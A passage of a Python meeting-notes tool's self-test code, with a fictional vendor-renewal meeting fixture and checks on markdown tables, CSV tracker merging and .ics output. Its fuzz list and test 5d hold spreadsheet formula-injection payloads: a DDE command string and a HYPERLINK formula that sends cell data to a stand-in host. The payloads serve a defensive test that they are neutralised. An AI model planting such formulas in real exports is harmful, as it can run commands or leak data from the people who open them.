            ics_path.unlink()
    except OSError as exc:
        raise Fail(f"cannot write artifacts into {out_dir}: {exc}", 2)

    added, updated, unchanged = append_tracker(rows, tracker_path, existing)

    exceptions = exception_items(m["commitments"])
    return {
        "follow_up": follow_up_path,
        "decisions": decisions_path,
        "tracker": tracker_path,
        "ics": ics_path if ics_text is not None else None,
        "commitments": len(m["commitments"]),
        "added": added,
        "updated": updated,
        "unchanged": unchanged,
        "events": event_count,
        "exceptions": len(exceptions),
        "role_owners": sum(1 for c in m["commitments"] if c["_role_owner"]),
        "disagreements": len(m["disagreements"]),
        "decided": len(m["decided"]),
        "m": m,
    }


FIXTURE = {
    "meeting": {
        "title": "Q3 operating review",
        "date": "2026-08-04",
        "timezone": "America/New_York",
        "participants": ["A. Rowan", "B. Iyer", "C. Delgado", "D. Fenn"],
        "prepared_by": "A. Rowan",
        "recorded": True,
        "consent_confirmed": True,
        "source": "transcript supplied by the user, 4 Aug 2026",
    },
    "decided": [
        {
            "id": "D1",
            "decision": "The vendor renewal moves to a 12-month term rather than 36 months.",
            "decided_by": "B. Iyer, with A. Rowan and C. Delgado agreeing",
            "basis": "Pricing is expected to be re-tendered in the first quarter of next year.",
            "quote": "Let's do twelve months. I am not signing thirty-six before we re-tender.",
            "speaker": "B. Iyer",
            "dissent": "D. Fenn preferred 36 months on price certainty and said so on the record.",
        }
    ],
    "discussed": [
        {
            "topic": "Headcount in the operations team",
            "summary": "Two views aired, no decision taken and no proposal put.",
            "quote": "We should talk about ops headcount at some point, but not today.",
        }
    ],
    "deferred": [
        {
            "item": "The insurance broker review",
            "until": "2026-09-15",
            "reason": "The current policy schedule was not available in the meeting.",
            "quote": "Park the broker review until we have the schedule in front of us, say mid-September.",
        }
    ],
    "commitments": [
        {
            "what": "Send the redlined 12-month vendor term sheet to the group",
            "owner": "B. Iyer",
            "due": "2026-08-11",
            "quote": "I will get the redline out to everyone by Tuesday next week.",
            "speaker": "B. Iyer",
            "confidence": "stated",
        },
        {
            "what": "Circulate the reconciliation of the July variance",
            "owner": "C. Delgado",
            "due": "2026-08-18",
            "quote": "I can have the July variance reconciled and circulated by the eighteenth.",
            "speaker": "C. Delgado",
            "confidence": "stated",
        },
        {
            "what": "Get a second quote from an alternative vendor",
            "owner": None,
            "due": "2026-08-25",
            "quote": "Somebody should get a second quote before we sign anything.",
            "speaker": "A. Rowan",
            "confidence": "stated",
        },
        {
            "what": "Update the risk register with the shortened vendor term",
            "owner": "D. Fenn",
            "due": None,
            "quote": "I'll put it in the risk register.",
            "speaker": "D. Fenn",
            "confidence": "stated",
        },
    ],
    "open_questions": [
        {
            "question": "Who signs the vendor agreement once the term is settled?",
            "raised_by": "C. Delgado",
            "quote": "And who actually signs this, in the end?",
        }
    ],
    "disagreements": [
        {
            "topic": "Whether the shortened term raises the renewal price risk",
            "positions": [
                {
                    "party": "D. Fenn",
                    "position": "A 12-month term exposes the group to a price increase at renewal.",
                    "quote": "Twelve months means we are back at the table in a year with no leverage.",
                },
                {
                    "party": "B. Iyer",
                    "position": "The re-tender is expected to reduce price, so the exposure runs the other way.",
                    "quote": "I disagree, the re-tender is what gives us leverage.",
                },
            ],
            "next_step": "Both positions to be put in writing before the September session.",
        }
    ],
    "holds": [
        {
            "title": "Vendor term sheet review call",
            "date": "2026-08-12",
            "time": "14:00",
            "duration_minutes": 45,
            "note": "Hold agreed in the meeting to walk the redline.",
        },
        {
            "title": "September operating review",
            "date": "2026-09-15",
            "duration_minutes": 60,
        },
    ],
}


def _expect(cond: bool, message: str):
    if not cond:
        raise Fail(f"verify failed: {message}", 3)


def _expect_tables_well_formed(text: str, label: str):
    """Every markdown table row has exactly as many cells as its header.

    A row with one cell too many is not a visible failure: GitHub, Obsidian and
    every other GFM renderer silently drop the overflow, so the last column of
    that row disappears and every value shifts one place left. That is how an
    unescaped pipe in the Flags cell deleted the Speaker column from the
    commitments table - in the document that goes to counsel - while every
    mechanical check in this file passed. The split honours the \\| escape that
    cell() writes, because splitting naively re-creates the bug inside the
    checker.
    """
    lines = text.splitlines()
    checked = 0
    for i, ln in enumerate(lines):
        nxt = lines[i + 1] if i + 1 < len(lines) else ""
        if not (
            ln.startswith("|")
            and nxt.startswith("|")
            and set(nxt.replace("|", "").replace(" ", "")) <= {"-", ":"}
            and nxt.strip("| ")
        ):
            continue
        width = len(re.split(r"(?<!\\)\|", ln.strip().strip("|")))
        j = i + 2
        while j < len(lines) and lines[j].startswith("|"):
            got = len(re.split(r"(?<!\\)\|", lines[j].strip().strip("|")))
            _expect(
                got == width,
                f"{label}: table row {j + 1} has {got} cells under a {width}-column header, "
                f"so a renderer drops the overflow and the last column vanishes: {lines[j][:120]}",
            )
            checked += 1
            j += 1
    return checked


REJECTION_CASES = 0


def _expect_rejects(payload: dict, needle: str, label: str, tmp: Path, tracker=None):
    """Assert the payload is rejected, with a reason a human can act on, and
    that no artifact directory was left behind.

    Counted, because a hand-maintained total in the summary and in
    references/verify-coverage.md drifts the first time a case is added.
    """
    global REJECTION_CASES
    REJECTION_CASES += 1
    p = tmp / f"bad-{hashlib.sha1(label.encode()).hexdigest()[:10]}.json"
    p.write_text(json.dumps(payload), encoding="utf-8")
    out = tmp / f"bad-out-{hashlib.sha1(label.encode()).hexdigest()[:10]}"
    try:
        emit(p, out, tracker)
    except Fail as exc:
        if needle.lower() not in exc.reason.lower():
            raise Fail(
                f"verify failed: {label} was rejected, but the reason did not mention "
                f"'{needle}'. Got: {exc.reason}",
                3,
            )
        leftovers = sorted(q.name for q in out.glob("*")) if out.exists() else []
        _expect(
            not leftovers,
            f"{label} was rejected but left artifacts behind: {leftovers}",
        )
        return
    raise Fail(f"verify failed: {label} was accepted and should have been rejected", 3)


def _expect_bad_date(value, label: str, tmp: Path):
    import copy

    bad = copy.deepcopy(FIXTURE)
    bad["commitments"][0]["due"] = value
    _expect_rejects(bad, "never infers a date", label, tmp)


def _property_test(tmp: Path) -> int:
    """Round-trip randomised extractions through main() and assert the contract.

    Every run must either exit 0 with every artifact it reported present, or exit
    1 or 2 with a stderr line starting 'error: ' and ZERO bytes changed in the
    tracker.
    Every assertion in this file above this point runs against one hand-built
    fixture that was authored to satisfy it; this is the part that does not.
    """
    import copy
    import io
    import random
    from contextlib import redirect_stderr, redirect_stdout

    rng = random.Random(20260806)
    tracker = tmp / "prop-tracker.csv"
    fuzz_participants = [
        5, "A. Rowan, B. Iyer", {"a": 1}, ["A. Rowan"], [], None, [["nested"]], True,
    ]
    fuzz_dates = [
        "August 2026", "Tuesday", "2026", "-1", "March 4", "4 August", "08/11/2026",
        "2026-13-45", "9999-12-31", "1200-01-01", None, "2026-08-11", 20260811, True,
    ]
    fuzz_durations = [True, 0, -30, 45, "45", 3.5, 100000, None]
    fuzz_titles = [
        "Q3 operating review", "四半期業績レビュー", "Совет директоров", "!!!", "",
        "Weekly sync", "  ", "=cmd|' /C calc'!A0",
    ]
    fuzz_keys = [None, "action_items", "commitmnets", "notes", "Meeting"]

    runs = 200
    for i in range(runs):
        d = copy.deepcopy(FIXTURE)
        d["meeting"]["title"] = rng.choice(fuzz_titles)
        d["meeting"]["participants"] = rng.choice(fuzz_participants)
        d["commitments"][rng.randrange(len(d["commitments"]))]["due"] = rng.choice(fuzz_dates)
        d["holds"][rng.randrange(len(d["holds"]))]["duration_minutes"] = rng.choice(fuzz_durations)
        if rng.random() < 0.3:
            d["deferred"][0]["until"] = rng.choice(fuzz_dates)
        stray = rng.choice(fuzz_keys)
        if stray:
            d[stray] = d.pop("commitments") if stray == "action_items" else []
        if rng.random() < 0.2:
            # Including dropping it entirely, under a fixture whose first hold always
            # carries a time: that is now a rejection rather than a silent UTC.
            tz_choice = rng.choice(["America/New_York", "Mars/Olympus", None, "__drop__"])
            if tz_choice == "__drop__":
                d["meeting"].pop("timezone", None)
            else:
                d["meeting"]["timezone"] = tz_choice
        if rng.random() < 0.1:
            d["holds"][0]["date"] = "2026-03-08"
            d["holds"][0]["time"] = "02:30"

        src = tmp / f"prop-{i}.json"
        src.write_text(json.dumps(d, default=str), encoding="utf-8")
        out = tmp / f"prop-out-{i}"
        before = tracker.read_bytes() if tracker.exists() else b""

        err, sout = io.StringIO(), io.StringIO()
        with redirect_stderr(err), redirect_stdout(sout):
            code = main([str(src), "--out", str(out), "--tracker", str(tracker)])

        if code == 0:
            produced = sorted(q.suffix for q in out.glob("*")) if out.exists() else []
            # Every property case keeps at least one dated hold, so the .ics is
            # always part of the deliverable here.
            _expect(
                produced.count(".md") == 2 and produced.count(".ics") == 1 and tracker.exists(),
                f"property case {i} exited 0 without all four artifacts: {produced}",
            )
        else:
            _expect(
                code in (1, 2),
                f"property case {i} exited {code}; only 0, 1 and 2 are contract exit codes",
            )
            lines = [ln for ln in err.getvalue().splitlines() if ln.strip()]
            _expect(
                bool(lines) and lines[-1].startswith("error: "),
                f"property case {i} exited {code} without an 'error: ' line: {lines[-1:]}",
            )
            _expect(
                "Traceback" not in err.getvalue(),
                f"property case {i} printed a raw traceback instead of a reason",
            )
            after = tracker.read_bytes() if tracker.exists() else b""
            _expect(
                after == before,
                f"property case {i} exited {code} but changed the tracker by "
                f"{len(after) - len(before)} bytes; the exit code says nothing was written",
            )
    return runs


def verify() -> None:
    import copy
    import io
    from contextlib import redirect_stderr

    noise = io.StringIO()
    with tempfile.TemporaryDirectory() as td, redirect_stderr(noise):
        tmp = Path(td)
        fx = tmp / "fixture.json"
        fx.write_text(json.dumps(FIXTURE, indent=2), encoding="utf-8")
        out = tmp / "out"

        r1 = emit(fx, out, None)

        for p in (r1["follow_up"], r1["decisions"], r1["tracker"], r1["ics"]):
            _expect(p.exists() and p.stat().st_size > 0, f"{p.name} was not written or is empty")

        # snapshot the first run's text before any later run rewrites the same slug
        with r1["ics"].open("r", encoding="utf-8", newline="") as fh:
            ics_text = fh.read()

        # 1. every tracker row carries a non-empty quote
        with r1["tracker"].open(encoding="utf-8", newline="") as fh:
            rows = list(csv.DictReader(fh))
        _expect(len(rows) == 4, f"expected 4 tracker rows, got {len(rows)}")
        for r in rows:
            _expect(bool(r["quote"].strip()), f"tracker row '{r['commitment'][:40]}' has no quote")
            _expect(bool(r["row_key"].strip()), "a tracker row has no row_key")

        # 2. ownerless and dateless items are marked, not filled in
        by_what = {r["commitment"]: r for r in rows}
        ownerless = by_what["Get a second quote from an alternative vendor"]
        _expect(ownerless["owner"] == NO_OWNER, f"ownerless commitment was given owner '{ownerless['owner']}'")
        _expect("NO-OWNER" in ownerless["flags"], "ownerless commitment is not flagged NO-OWNER")
        dateless = by_what["Update the risk register with the shortened vendor term"]
        _expect(dateless["due_date"] == NO_DATE, f"dateless commitment was given date '{dateless['due_date']}'")
        _expect("NO-DATE" in dateless["flags"], "dateless commitment is not flagged NO-DATE")

        follow = r1["follow_up"].read_text(encoding="utf-8")
        # 2a. a named owner is never filed under a heading that says nobody owns
        # it, and the missing owner and the missing date get separate headings.
        _expect("## Owner named, no date agreed" in follow, "follow-up has no owner-but-no-date section")
        _expect("## Agreed with nobody named" in follow, "follow-up has no unowned section")
        no_date_block = follow[
            follow.index("## Owner named, no date agreed") : follow.index("## Agreed with nobody named")
        ]
        _expect("risk register" in no_date_block, "the owned, undated item is under the wrong heading")
        _expect("D. Fenn" in no_date_block, "the owned, undated item lost its owner")
        _expect("second quote" not in no_date_block, "an unowned item is filed under 'Owner named'")
        unowned_block = follow[
            follow.index("## Agreed with nobody named") : follow.index("## Open questions")
        ]
        _expect("second quote" in unowned_block, "ownerless item is not in the follow-up unowned block")
        _expect("risk register" not in unowned_block, "an owned item is filed under 'nobody named'")
        commit_block = follow.split("## Commitments")[1].split("## Owner named")[0]
        _expect(
            "second quote" not in commit_block and "risk register" not in commit_block,
            "an item missing an owner or a date leaked into the assigned commitments list",
        )
        _expect("B. Iyer" in commit_block, "the fully specified commitment is not under ## Commitments")

        # 2b. the follow-up is real markdown, not plain text under a .md extension
        heads = [ln for ln in follow.splitlines() if ln.startswith("## ")]
        _expect(
            heads
            == [
                "## Decided",
                "## Not agreed",
                "## Discussed, no decision taken",
                "## Deferred",
                "## Commitments",
                "## Owner named, no date agreed",
                "## Agreed with nobody named",
                "## Open questions",
                "## Dates",
            ],
            f"follow-up headings are wrong or out of order: {heads}",
        )
        _expect(follow.startswith("# Follow-up: "), "follow-up has no H1 title")
        lines = follow.splitlines()
        for n, ln in enumerate(lines):
            if ln.startswith("#"):
                _expect(
                    n == 0 or lines[n - 1] == "",
                    f"heading '{ln}' has no blank line before it, so it renders as body text",
                )
                _expect(
                    n + 1 < len(lines) and lines[n + 1] == "",
                    f"heading '{ln}' has no blank line after it",
                )
            if ln.startswith("  - "):
                _expect(
                    lines[n - 1].startswith("- ") or lines[n - 1].startswith("  - "),
                    f"continuation line '{ln[:40]}' is not nested under a list item",
                )
        try:
            import markdown as _md

            html = _md.markdown(follow)
            _expect("<h2>Not agreed</h2>" in html, "'Not agreed' does not render as a heading")
            _expect(html.count("<li>") >= 12, f"list items collapsed into prose: {html.count('<li>')}")
        except ImportError:
            pass

        # 2c. the DATES block carries the time of a timed hold
        dates_block = follow.split("## Dates")[1]
        _expect(
            "12 August 2026, 14:00 America/New_York: Vendor term sheet review call" in dates_block,
            "the DATES block dropped the time of the timed hold",
        )
        _expect(
            "It carries no quotes from the meeting." in follow,
            "the follow-up does not tell the reader the .ics is quote-free",
        )

        # 3. disagreement is surfaced, not smoothed
        _expect("## Not agreed" in follow, "follow-up does not surface the disagreement")
        dis = follow[follow.index("## Not agreed") :]
        _expect("D. Fenn" in dis and "B. Iyer" in dis, "both positions are not named under 'Not agreed'")
        rec = r1["decisions"].read_text(encoding="utf-8")
        _expect("## Not agreed" in rec, "decisions record has no 'Not agreed' section")
        _expect(
            "Twelve months means we are back at the table" in rec,
            "the dissenting quote is missing from the decisions record",
        )
        _expect("## Decided" in rec and "## Discussed, no decision taken" in rec and "## Deferred" in rec,
                "decisions record does not separate decided from discussed from deferred")

        # 3b. every table in BOTH artifacts has rows the width of its header.
        # Only the decisions record's tables were ever checked, and only for a
        # pipe inside a quote.
        checked = _expect_tables_well_formed(rec, "decisions record")
        checked += _expect_tables_well_formed(follow, "follow-up")
        _expect(checked >= 6, f"the table-shape check found only {checked} rows to check")

        # 3c. the attribution line reads as English whatever is in decided_by.
        # It used to be inlined as "(decided by {text})", which turned a decided_by
        # holding more than a name - the case the schema exists for, someone put it
        # to the room and one person did not answer - into broken English on the
        # single most carefully read line in the packet.
        _expect(
            "(decided by" not in follow,
            "the follow-up still inlines decided_by mid-sentence; anything longer than a "
            "name reads as broken English there",
        )
        _expect(
            "  - Decided by: B. Iyer, with A. Rowan and C. Delgado agreeing" in follow,
            "the follow-up does not carry the attribution on its own labelled line",
        )
        prose = copy.deepcopy(FIXTURE)
        prose["decided"][0]["decided_by"] = (
            "A. Rowan put it to the room. B. Iyer assented. C. Delgado had left by then."
        )
        prose["decided"][0]["not_answered_by"] = ["D. Fenn"]
        pfx2 = tmp / "prose.json"
        pfx2.write_text(json.dumps(prose), encoding="utf-8")
        pr = emit(pfx2, tmp / "prose-out", tmp / "prose-tracker.csv")
        pfollow = pr["follow_up"].read_text(encoding="utf-8")
        prec2 = pr["decisions"].read_text(encoding="utf-8")
        _expect(
            "  - Decided by: A. Rowan put it to the room. B. Iyer assented." in pfollow,
            "a multi-sentence decided_by is not rendered on its own line in the follow-up",
        )
        _expect(
            "(decided by A. Rowan put it to the room" not in pfollow,
            "a multi-sentence decided_by was inlined into a parenthetical and reads as broken English",
        )
        # 3d. a proposition put to the room that one person did not answer is
        # recorded as exactly that, in both artifacts, in the script's own words -
        # not as agreement, not as dissent, and not dropped.
        sentence = (
            "D. Fenn is not recorded as answering when this was put to the room. "
            "No agreement by D. Fenn is recorded and none is assumed here."
        )
        _expect(sentence in pfollow, "the follow-up does not record the non-response")
        _expect(
            "- Not recorded as answering: D. Fenn. No agreement by D. Fenn is recorded "
            "and none is assumed here." in prec2,
            "the decisions record does not record the non-response",
        )
        rec_decided = prec2.split("## Decided")[1].split("## Not agreed")[0]
        _expect(
            rec_decided.index("Recorded dissent") < rec_decided.index("Not recorded as answering"),
            "the non-response is not printed directly under the dissent line, which is the "
            "adjacency that stops 'no dissent recorded' being read as unanimity",
        )
        two = copy.deepcopy(FIXTURE)
        two["decided"][0]["not_answered_by"] = ["D. Fenn", "C. Delgado"]
        t2 = tmp / "two-silent.json"
        t2.write_text(json.dumps(two), encoding="utf-8")
        r_two = emit(t2, tmp / "two-out", tmp / "two-tracker.csv")
        _expect(
            "D. Fenn and C. Delgado are not recorded as answering" in r_two["follow_up"].read_text(encoding="utf-8"),
            "two non-responses are not named together in a grammatical sentence",
        )
        str_silent = copy.deepcopy(FIXTURE)
        str_silent["decided"][0]["not_answered_by"] = "D. Fenn"
        _expect_rejects(str_silent, "must be a list of names", "not_answered_by as a bare string", tmp)

        # 3e. an abstention is not a position. Recording "declined to state a
        # position" in the position field states one on that person's behalf, and
        # it lands in a document they receive.
        abst = copy.deepcopy(FIXTURE)
        abst["disagreements"][0]["positions"].append(
            {
                "party": "C. Delgado",
                "stance": "declined_to_state",
                "quote": "I am not going to take a view on this one.",
            }
        )
        afx = tmp / "abstain.json"
        afx.write_text(json.dumps(abst), encoding="utf-8")
        ar = emit(afx, tmp / "abstain-out", tmp / "abstain-tracker.csv")
        arec = ar["decisions"].read_text(encoding="utf-8")
        _expect(
            "C. Delgado: Declined to state a position." in arec,
            "an abstention is not rendered as an abstention in the decisions record",
        )
        _expect(
            "I am not going to take a view on this one." in arec,
            "an abstention lost its quote",
        )
        one_side = copy.deepcopy(FIXTURE)
        one_side["disagreements"][0]["positions"] = [
            one_side["disagreements"][0]["positions"][0],
            {"party": "C. Delgado", "stance": "abstained", "quote": "No view from me."},
        ]
        _expect_rejects(
            one_side, "at least two positions", "one position plus an abstention", tmp
        )
        bad_stance = copy.deepcopy(FIXTURE)
        bad_stance["disagreements"][0]["positions"][0]["stance"] = "pushed back hard"
        _expect_rejects(bad_stance, "stance must be one of", "an invented stance", tmp)

        # 4. re-running the same meeting changes nothing
        r2 = emit(fx, out, None, overwrite=True)
        with r1["tracker"].open(encoding="utf-8", newline="") as fh:
            rows2 = list(csv.DictReader(fh))
        _expect(len(rows2) == 4, f"second run duplicated rows: {len(rows2)} rows, expected 4")
        _expect(
            (r2["added"], r2["updated"], r2["unchanged"]) == (0, 0, 4),
            f"second run reported added={r2['added']} updated={r2['updated']} unchanged={r2['unchanged']}",
        )

        # 4b. the prescribed loop: ask the room, fill in the blank, re-run.
        # The correction must land on the SAME row, and a hand-edited status
        # must survive it.
        text = r1["tracker"].read_text(encoding="utf-8")
        r1["tracker"].write_text(text.replace(",open,", ",done,", 1), encoding="utf-8")
        edited_key = rows[0]["row_key"]

        filled = copy.deepcopy(FIXTURE)
        filled["commitments"][3]["due"] = "2026-08-20"   # was [NO DATE AGREED]
        filled["commitments"][2]["owner"] = "A. Rowan"   # was [NO OWNER NAMED]
        ffx = tmp / "filled.json"
        ffx.write_text(json.dumps(filled), encoding="utf-8")
        r3 = emit(ffx, out, None, overwrite=True)
        with r1["tracker"].open(encoding="utf-8", newline="") as fh:
            rows3 = list(csv.DictReader(fh))
        _expect(
            len(rows3) == 4,
            f"filling in a missing owner or date duplicated rows: {len(rows3)}, expected 4",
        )
        _expect(
            (r3["added"], r3["updated"]) == (0, 2),
            f"filling in owner and date reported added={r3['added']} updated={r3['updated']}, expected 0 and 2",
        )
        by3 = {r["commitment"]: r for r in rows3}
        fixed_date = by3["Update the risk register with the shortened vendor term"]
        _expect(
            fixed_date["due_date"] == "2026-08-20",
            f"the corrected date did not reach the tracker: {fixed_date['due_date']}",
        )
        _expect("NO-DATE" not in fixed_date["flags"], "the NO-DATE flag survived a corrected date")
        fixed_owner = by3["Get a second quote from an alternative vendor"]
        _expect(fixed_owner["owner"] == "A. Rowan", f"the named owner did not reach the tracker: {fixed_owner['owner']}")
        _expect("NO-OWNER" not in fixed_owner["flags"], "the NO-OWNER flag survived a named owner")
        kept = [r for r in rows3 if r["row_key"] == edited_key]
        _expect(len(kept) == 1 and kept[0]["status"] == "done",
                "a hand-edited status did not survive a re-run")

        # 5. the .ics parses and holds the expected events on the expected dates
        _expect("\r\n" in ics_text, ".ics does not use CRLF line endings")
        _expect("\n" not in ics_text.replace("\r\n", ""), ".ics contains a bare LF")
        for line in ics_text.split("\r\n"):
            _expect(len(line.encode("utf-8")) <= 75, f".ics line exceeds 75 octets: {line[:40]}")
        events = parse_ics(ics_text)
        _expect(len(events) == 6, f"expected 6 events in the .ics, got {len(events)}")
        allday = {e["DTSTART;VALUE=DATE"] for e in events if "DTSTART;VALUE=DATE" in e}
        _expect(
            allday == {"20260811", "20260818", "20260825", "20260915"},
            f"all-day event dates are wrong: {sorted(allday)}",
        )
        timed = [e["DTSTART"] for e in events if "DTSTART" in e]
        _expect(timed == ["20260812T180000Z"], f"timed hold is not 14:00 New York in UTC: {timed}")
        timed_end = [e["DTEND"] for e in events if "DTSTART" in e]
        _expect(timed_end == ["20260812T184500Z"], f"timed hold is not 45 minutes long: {timed_end}")
        _expect(len({e["UID"] for e in events}) == 6, ".ics contains duplicate UIDs")

        # 5b. NO quote from the meeting reaches the default .ics
        for src in (
            [c["quote"] for c in FIXTURE["commitments"]]
            + [d["quote"] for d in FIXTURE["deferred"]]
            + [p["quote"] for g in FIXTURE["disagreements"] for p in g["positions"]]
            + [d["quote"] for d in FIXTURE["decided"]]
        ):
            _expect(
                ics_escape(src)[:40] not in ics_text,
                f"a verbatim quote leaked into the default .ics: {src[:40]}",
            )
        _expect(
            "in the decisions record" in ics_text,
            ".ics does not point the reader at the decisions record for the quote",
        )
        q_ics, _ = build_ics(validate(load_extraction(fx)), ics_quotes=True)
        _expect(
            ics_escape(FIXTURE["commitments"][0]["quote"])[:40] in q_ics,
            "--ics-quotes did not put the quote back",
        )

        # 5c. a hold blocks the calendar whether or not it has a time;
        # a due date never does
        for e in events:
            _expect("DESCRIPTION" in e, f"event {e['SUMMARY']} has no DESCRIPTION")
        by_summary = {e["SUMMARY"]: e for e in events}
        _expect(
            by_summary["September operating review"].get("TRANSP") == "OPAQUE",
            "the all-day hold is marked free; colleagues would book straight over it",
        )
        _expect(
            by_summary["Vendor term sheet review call"].get("TRANSP") == "OPAQUE",
            "the timed hold is not marked busy",
        )
        for e in events:
            if e["SUMMARY"].startswith("Due:") or e["SUMMARY"].startswith("Deferred item"):
                _expect(
                    e.get("TRANSP") == "TRANSPARENT",
                    f"a due date is marked busy and would block a calendar: {e['SUMMARY']}",
                )

        # a quote containing a pipe must not break the decisions-record tables
        piped = copy.deepcopy(FIXTURE)
        piped["commitments"][0]["quote"] = "I will send it | by Tuesday"
        pfx = tmp / "piped.json"
        pfx.write_text(json.dumps(piped), encoding="utf-8")
        pres = emit(pfx, tmp / "piped-out", tmp / "piped-tracker.csv")
        prec = pres["decisions"].read_text(encoding="utf-8")
        row = [ln for ln in prec.splitlines() if "I will send it" in ln][0]
        _expect(row.count("|") - row.count("\\|") == 7, f"a pipe in a quote broke a table row: {row}")
        _expect_tables_well_formed(prec, "decisions record with a piped quote")

        # a commitment that is BOTH unowned and undated carries two flags, and the
        # flags were the one cell in the table not escaped. Pipe-joined, they split
        # the row into seven cells under a six-column header; GFM drops the
        # overflow, so the Speaker column disappeared from exactly the rows this
        # record exists to surface, in the file that gets forwarded to counsel.
        both = copy.deepcopy(FIXTURE)
        both["commitments"][2]["due"] = None            # already had no owner
        bfx = tmp / "both-flags.json"
        bfx.write_text(json.dumps(both), encoding="utf-8")
        bres = emit(bfx, tmp / "both-out", tmp / "both-tracker.csv")
        brec = bres["decisions"].read_text(encoding="utf-8")
        _expect_tables_well_formed(brec, "decisions record with a doubly flagged commitment")
        brow = [ln for ln in brec.splitlines() if "Get a second quote" in ln and ln.startswith("|")][0]
        cells = [c.strip() for c in re.split(r"(?<!\\)\|", brow.strip().strip("|"))]
        _expect(
            len(cells) == 6,
            f"a doubly flagged commitment produced {len(cells)} cells under a 6-column header: {brow}",
        )
        _expect(
            cells[3] == "NO-OWNER, NO-DATE",
            f"the flags cell is not one readable cell: {cells[3]!r}",
        )
        _expect(
            cells[5] == "A. Rowan",
            f"the speaker was dropped from a doubly flagged row: {cells[5]!r}",
        )
        with (tmp / "both-tracker.csv").open(encoding="utf-8", newline="") as fh:
            btrack = {r["commitment"]: r for r in csv.DictReader(fh)}
        _expect(
            btrack["Get a second quote from an alternative vendor"]["flags"] == "NO-OWNER|NO-DATE",
            "the tracker's pipe-joined flags column changed; row_key and the merge depend on it",
        )
        # a re-run produces the same UIDs, so re-importing updates rather than duplicates
        ics2, _ = build_ics(validate(load_extraction(fx)))
        _expect(
            {e["UID"] for e in parse_ics(ics2)} == {e["UID"] for e in events},
            "event UIDs are not stable across runs; re-importing would duplicate",
        )

        # 5d. spreadsheet formula injection is neutralised in every text column
        inj = copy.deepcopy(FIXTURE)
        inj["meeting"]["title"] = "=cmd|' /C calc'!A0"
        inj["commitments"][0]["what"] = '=HYPERLINK("http://x/?d="&A1,"Click")'
        inj["commitments"][0]["owner"] = "+B. Iyer"
        inj["commitments"][0]["quote"] = "-1+1 said B. Iyer"
        inj["commitments"][0]["speaker"] = "@B. Iyer"
        ifx = tmp / "inject.json"
        ifx.write_text(json.dumps(inj), encoding="utf-8")
        itr = tmp / "inject-tracker.csv"
        emit(ifx, tmp / "inject-out", itr)
        with itr.open(encoding="utf-8", newline="") as fh:
            irows = list(csv.DictReader(fh))
        for r in irows:
            for col in ("meeting_title", "commitment", "owner", "due_date", "quote", "speaker"):
                _expect(
                    (r[col] or " ")[0] not in "=+-@\t\r",
                    f"tracker column {col} starts with a formula character: {r[col][:30]}",
                )
        _expect(
            any(r["commitment"].startswith("'=HYPERLINK") for r in irows),
            "the injected formula was not neutralised with a leading apostrophe",
        )

        # 5e. a newline in a free-text field cannot become markdown block structure.
        # Only cell() collapsed newlines and cell() runs inside tables, so a two-line
        # verbatim quote - entirely ordinary in a transcript - emitted a real heading
        # into both artifacts and broke the follow-up's nine-H2 contract, which is
        # the contract asserted above against a fixture that has no multi-line value.
        nl = copy.deepcopy(FIXTURE)
        nl["decided"][0]["quote"] = "Let's do twelve months.\n## Next topic\nEveryone agreed."
        nl["commitments"][0]["what"] = "Send the redline\n\n# Injected heading"
        nfx = tmp / "newline.json"
        nfx.write_text(json.dumps(nl), encoding="utf-8")
        nres = emit(nfx, tmp / "newline-out", tmp / "newline-tracker.csv")
        nfollow = nres["follow_up"].read_text(encoding="utf-8")
        nrec = nres["decisions"].read_text(encoding="utf-8")
        nheads = [ln for ln in nfollow.splitlines() if ln.startswith("#")]
        _expect(
            nheads == [f"# Follow-up: {FIXTURE['meeting']['title']}"] + heads,
            f"a newline in a free-text field became markdown block structure: {nheads}",
        )
        _expect(
            not any(
                ln.startswith("## Next topic") or ln.startswith("# Injected")
                for ln in nrec.splitlines()
            ),
            "a newline in a verbatim quote emitted a real heading in the decisions record",
        )
        _expect(
            "Let's do twelve months. ## Next topic Everyone agreed." in nrec,
            "the words of a multi-line quote were not preserved on one line",
        )

        # 5f. a meeting with no commitments still gets a tracker on disk. The write
        # used to be skipped whenever nothing was added or updated, so a first run
        # with no commitments reported a tracker path at exit 0 for a file that had
        # never been created.
        nocom = {"meeting": FIXTURE["meeting"], "discussed": FIXTURE["discussed"]}
        ncfx = tmp / "no-commitments.json"
        ncfx.write_text(json.dumps(nocom), encoding="utf-8")
        nctr = tmp / "no-commitments-tracker.csv"
        ncres = emit(ncfx, tmp / "no-commitments-out", nctr)
        _expect(
            nctr.exists(),
            "a meeting with no commitments reported a tracker path that was never written",
        )
        with nctr.open(encoding="utf-8", newline="") as fh:
            ncreader = csv.DictReader(fh)
            _expect(
                (ncreader.fieldnames or []) == TRACKER_COLUMNS,
                "the tracker written for a meeting with no commitments has the wrong header",
            )
            _expect(not list(ncreader), "a meeting with no commitments produced tracker rows")
        _expect(
            (ncres["added"], ncres["updated"], ncres["unchanged"]) == (0, 0, 0),
            "a meeting with no commitments did not report 0 added, 0 updated, 0 unchanged",
        )

        # 5g. a meeting where nobody said a date gets NO calendar file. It used to
        # get BEGIN:VCALENDAR / END:VCALENDAR with nothing between them, which RFC
        # 5545 s3.6 does not allow and no importer accepts, while parse_ics checked
        # only the outer wrapper and called it valid.
        nodate = copy.deepcopy(FIXTURE)
        for c in nodate["commitments"]:
            c["due"] = None
        nodate["deferred"][0]["until"] = None
        nodate.pop("holds")
        ndfx = tmp / "no-dates.json"
        ndfx.write_text(json.dumps(nodate), encoding="utf-8")
        ndout = tmp / "no-dates-out"
        ndres = emit(ndfx, ndout, tmp / "no-dates-tracker.csv")
        _expect(
            ndres["events"] == 0 and ndres["ics"] is None,
            "a meeting with no dates reported a calendar file it should not have written",
        )
        _expect(
            not list(ndout.glob("*.ics")),
            "a meeting with no dates wrote a VCALENDAR with no components, which is not "
            "valid RFC 5545 and does not import",
        )
        for p in (ndres["follow_up"], ndres["decisions"], ndres["tracker"]):
            _expect(p.exists() and p.stat().st_size > 0, f"{p.name} was not written or is empty")
        ndfollow = ndres["follow_up"].read_text(encoding="utf-8")
        _expect(
            "there is no calendar file with this note" in ndfollow,
            "the follow-up does not tell the reader why no calendar file came with it",
        )
        _expect(
            "## Dates" in ndfollow,
            "the Dates section stopped printing when there was nothing in it",
        )
        empty_cal = "BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n"
        empty_reason = ""
        try:
            parse_ics(empty_cal)
        except Fail as exc:
            empty_reason = exc.reason
        _expect(
            bool(empty_reason),
            "parse_ics called a VCALENDAR with no components valid; RFC 5545 requires at "
            "least one, so the self-check would pass a file that will not import",
